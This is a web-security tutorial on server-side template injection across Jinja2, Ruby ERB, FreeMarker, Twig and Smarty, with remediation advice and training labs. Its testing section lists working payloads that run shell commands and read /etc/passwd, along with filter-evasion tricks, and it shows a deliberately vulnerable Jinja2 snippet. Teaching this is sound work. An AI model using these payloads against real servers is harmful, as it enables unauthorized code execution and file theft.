---
cover:
  image: "cover.png"
  relative: true
title: "Server-Side Template Injection"
date: 2026-12-26
slug: "server-side-template-injection"
categories: ["Server-Side Template Injection"]
author: "Bhagirath Saxena"
description: "SSTI explained: how user input reaching a template engine (Jinja2, Ruby ERB, FreeMarker, Smarty) leads to data disclosure and remote code execution, with detection payloads, secure code and labs."
summary: "SSTI explained: how user input reaching a template engine (Jinja2, Ruby ERB, FreeMarker, Smarty) leads to data disclosure and remote code execution, with detection payloads, secure code and labs."
ShowToc: true
TocOpen: false
---

## What is Server-Side Template Injection?

Server-Side Template Injection (SSTI) happens when user input is embedded into a template that the server then **evaluates**, rather than being passed in as data. Template engines are mini programming languages, so injecting into one often escalates from "reflected text" straight to **remote code execution**.

### Why It's Dangerous

- **Remote code execution** — most engines expose a path to the OS (reading files, running commands).
- **Data disclosure** — access to application objects, config, and secrets in scope.
- **Easy to miss** — it hides behind ordinary-looking features like "personalised email", "custom landing page", or "welcome, {name}".

## How Attackers Exploit It

The labs cover four different engines — **Jinja2 (Flask), Ruby ERB, FreeMarker, and Smarty** — which is the key point: the vulnerability is engine-agnostic, only the syntax changes.

### Detection

A math probe tells you input is being evaluated: send `{{7*7}}` (Jinja2/Twig), `${7*7}` (FreeMarker), `<%= 7*7 %>` (ERB), or `{7*7}` (Smarty). If the response shows `49`, the template engine ran your input.

### The vulnerable pattern

```python:vulnerable
# User input becomes part of the template SOURCE, so it gets evaluated.
from jinja2 import Template
def greet(name):
    return Template("Hello " + name + "!").render()   # name = {{7*7}} -> "Hello 49!"
# From 49 it's a short step to {{ ''.__class__...__ }} gadgets -> RCE.
```

```python:secure
# Input is DATA passed to a fixed template, never concatenated into it.
from jinja2 import Template
TEMPLATE = Template("Hello {{ name }}!")
def greet(name):
    return TEMPLATE.render(name=name)   # {{7*7}} renders literally as text
```

### From detection to RCE

Once evaluation is confirmed, attackers walk the engine's object graph to reach OS primitives — Python's `__subclasses__` gadget chains, ERB/Smarty's direct access to system calls, FreeMarker's `Execute` class. The onboarding/sign-up labs show this starting from something as innocent as a **Name** field.

## Remediation

- **Never concatenate user input into template source.** Pass it as a context variable.
- Use **logic-less or sandboxed** templates where possible, and keep user data out of the template language entirely.
- Treat any "custom template / personalisation" feature as high-risk and review it specifically.
- Run the renderer with least privilege and strong egress/exec restrictions as defence-in-depth.

## Testing Methodology

### Where to inject

Anywhere user input is rendered back through a template: search bars, contact/feedback forms, profile name/username, email and notification templates, report/invoice generators, and CMS theme/template editors. In short — try SSTI wherever you try XSS.

### Detect and fingerprint the engine

Send the request to Intruder, mark the input as the position, and try detection payloads (keep URL-encoding on):

```text
${7*77777}
#{7*77777}
{{7*77777}}
{{7*'77777'}}
<%= 7*77777 %>
```

Search the responses for `544439` (= 7 × 77777). Which syntax evaluates tells you the engine — Jinja2/Twig (`{{ }}`), Freemarker (`${ }`), Ruby ERB (`<%= %>`), and so on.

### Exploit — read a file, then escalate

Send a confirmed request back to Intruder, drop an engine-specific payload, and grep the responses with a regex (`root:[^:]*:` or `root:`):

```text
# Jinja2 / Python
{{ cycler.__init__.__globals__.os.popen('cat /etc/passwd').read() }}
{% import os %}{{ os.popen('cat /etc/passwd').read() }}
# Twig / PHP
{{ shell_exec("cat /etc/passwd") }}
# Freemarker
<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("cat /etc/passwd") }
# Ruby ERB
<%= %x(cat /etc/passwd) %>
```

If `cat` is filtered, swap in `tac`, `less`, `head`, `nl`, `strings`, or an obfuscated path like `/???/???/c?t$IFS/???/p?s?w?`. If you don't see output where you expect it, hunt for the reflection point — the result may render on a different page.

## Practice Labs

Hands-on labs for this category on the KrazePlanet platform:

- [Flask Jinja2 Template Injection to RCE](/blogs/accounts/)
- [Ruby ERB SSTI — CMS Landing Page Studio](/blogs/erb/)
- [FreeMarker SSTI — Customer Onboarding & Survey](/blogs/freemarker/)
- [Smarty Template Injection Allows RCE](/blogs/invite/)
- [SSTI on Name Parameter During Sign Up](/blogs/onboarding/)
